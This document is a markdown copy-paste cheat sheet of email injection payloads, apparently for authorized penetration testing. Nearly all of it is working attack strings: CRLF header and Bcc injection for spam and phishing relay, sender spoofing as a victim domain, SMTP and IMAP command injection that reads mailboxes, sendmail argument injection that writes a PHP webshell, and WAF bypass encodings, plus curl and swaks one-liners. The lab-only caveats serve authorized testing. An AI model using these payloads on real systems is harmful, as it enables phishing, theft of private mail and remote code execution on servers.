# Payloads & Cheat Sheet

Copy-paste library. Replace `‹you›@oast.site` with **your own** inbox/collaborator
and `‹victim-domain›` with the in-scope domain. Line breaks shown as `%0a` (lone
LF — try first) / `%0d%0a` (full CRLF); send the raw byte in non-URL contexts
(JSON, headers, Burp Repeater). Everything that delivers live mail or writes a
file is **lab/authorized-only**. Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## 1. Detection canaries (send one field at a time)

```
John%0aX-Canary-zqxj9:1                 # lone-LF header probe ★
John%0d%0aX-Canary-zqxj9:1              # full-CRLF probe
John%0dX-Canary-zqxj9:1                 # lone-CR probe
John%0aBcc:‹you›@oast.site              # recipient-echo probe (best oracle) ★
John%0a%0aINJECTED-BODY-zqxj9           # body-reach probe
John%250d%250aX-Canary-zqxj9:1          # double-encoded (single-decode WAF)
John%E5%98%8A%E5%98%8DX-Canary:1        # unicode→CRLF
```

## 2. Recipient injection (spam/phish relay — lab-only)

```
%0aBcc:‹you›@oast.site
%0aCc:‹you›@oast.site
%0aTo:‹you›@oast.site
a@a.test,‹you›@oast.site;‹you›+2@oast.site          # comma/semicolon split
%0aBcc:‹you›+1@oast.site%0aBcc:‹you›+2@oast.site     # fan-out (your addrs only)
```

## 3. Sender spoofing

```
%0aFrom:IT Security <security@‹victim-domain›>
%0aReply-To:‹you›@oast.site
%0aReturn-Path:‹you›@oast.site
%0aSender:security@‹victim-domain›%0aErrors-To:‹you›@oast.site
Support Team <support@‹victim-domain›>              # display-name-only (no CRLF)
x" <‹you›@oast.site>%0aBcc:‹you›@oast.site           # From "name" <addr> breakout
```

## 4. Body / HTML / content injection

```
%0a%0aURGENT: verify at https://‹you›.oast.site
%0aContent-Type:text/html%0a%0a<a href="https://‹you›.oast.site">Verify</a>
%0aContent-Transfer-Encoding:base64%0a%0aPGI+aGk8L2I+          # base64 body
```

## 5. MIME / attachment injection

```
%0aContent-Type:multipart/mixed;boundary=zqxj%0a%0a--zqxj%0aContent-Type:text/html%0a%0a<b>phish</b>%0a--zqxj--
# attachment (benign .txt, base64 "POC"):
%0aContent-Type:multipart/mixed;boundary=zqxj%0a%0a--zqxj%0aContent-Type:application/octet-stream%0aContent-Disposition:attachment;filename=%22poc.txt%22%0aContent-Transfer-Encoding:base64%0a%0aUE9DCg==%0a--zqxj--
```

## 6. Subject / RFC 2047 encoded-word

```
Hello%0aBcc:‹you›@oast.site
=?utf-8?B?SGVsbG8NCkJjYzogeW91QG9hc3Quc2l0ZQ==?=     # B64 of "Hello\r\nBcc: you@oast.site"
=?utf-8?Q?Bc?==?utf-8?Q?c=3A?=‹you›@oast.site         # keyword split across encoded-words
Hello%0d%0a X-Injected:1                              # fold (leading space)
```

## 7. SMTP command injection (lab-only)

```
a@a.test%0d%0aRCPT TO:<‹you›@oast.site>
a@a.test%0d%0aMAIL FROM:<security@‹victim-domain›>
a@a.test%0d%0aRSET%0d%0aMAIL FROM:<‹you›@oast.site>
a@a.test%0d%0aDATA%0d%0aSubject:Spoofed%0d%0aFrom:boss@‹victim-domain›%0d%0a%0d%0abody%0d%0a.%0d%0a
# OWASP three-part forged transaction:
a@a.test%0d%0aMAIL FROM:<x@ext.test>%0d%0aRCPT TO:<‹you›@oast.site>%0d%0aDATA%0d%0aSubject:x%0d%0a%0d%0ax%0d%0a.%0d%0a
```

## 8. IMAP command injection (webmail)

```
mailbox=INBOX%22%0d%0aV1 CAPABILITY%0d%0aV2 SELECT %22INBOX
mailbox=INBOX%22%0d%0aV1 LIST %22%22 *%0d%0aV2 SELECT %22INBOX
mailbox=INBOX%22%0d%0aV1 FETCH 1:* (BODY[])%0d%0aV2 SELECT %22INBOX
mailbox=INBOX%22%0d%0aV1 SELECT %22user.victim.Sent
mailbox=INBOX%22%0d%0aV1 CREATE %22zqxj%0d%0aV2 SELECT %22INBOX
# pre-auth via login params:
user=%22%0d%0aV1 CAPABILITY%0d%0aV2 LOGIN %22x   &   pass=%22x%22
```

## 9. Mailer argument injection → file write / RCE (lab-only)

```
# PHP mail() 5th-arg / sendmail -X webshell (from = user input):
example@example.com -OQueueDirectory=/tmp -X/var/www/html/rce.php
#   body: <?php system($_GET['c']); ?>   →  /rce.php?c=id
# alternate config read:
example@example.com -C/tmp/evil.cf
# FILTER_VALIDATE_EMAIL-passing payload (Sonar):
'a."'\ -OQueueDirectory=\%0D<?=eval($_GET[c])?>\ -X/var/www/html/"@a.php
# PHPMailer CVE-2016-10033 Sender (representative; version-specific):
"attacker\" -oQ/tmp/ -X/var/www/html/phpcode.php  x"@‹host›
```
⚑ Prefer a **benign uniquely-named marker file** for the PoC; delete any shell.

## 10. WAF / validator bypass quick ladder

```
%0a   →   %0d%0a   →   %0d   →   %250d%250a   →   %25%30%64%25%30%61   →   %E5%98%8A%E5%98%8D   →   %u000d%u000a
# keyword evasion:
%0aB%00cc:‹you›@oast.site        %0abCc :‹you›@oast.site        %0a bcc:‹you›@oast.site (fold)
# weak-validator passthrough:
"a\nBcc:‹you›@oast.site"@x.test        a(bcc)@x.test
```

## 11. One-liners

```bash
# swaks: send a test mail to your own inbox through the target MTA (authorized)
swaks --to ‹you›@oast.site --from a@a.test --server ‹target-mx› --header "Subject: poc"

# curl: POST a contact form with a lone-LF Bcc injection (URL-encoded)
curl -s 'https://‹target›/contact' \
  --data-urlencode 'name=John
Bcc:‹you›@oast.site' --data 'message=hi'      # literal newline in the field
```

## 12. Polyglot spray value (low-noise multi-sink probe)

One value that plants a marker header, a self-Bcc, and a body marker — fire it at
every mail field, then check your inbox for which rendered:
```
zqxj9%0d%0aX-Canary-zqxj9:1%0aBcc:‹you›+zqxj9@oast.site%0a%0aBODY-zqxj9
```
> ⚑ A grep/echo match is not delivery. Confirm with the actual received message
> (or server reply) and respect program rate limits and out-of-scope lists.
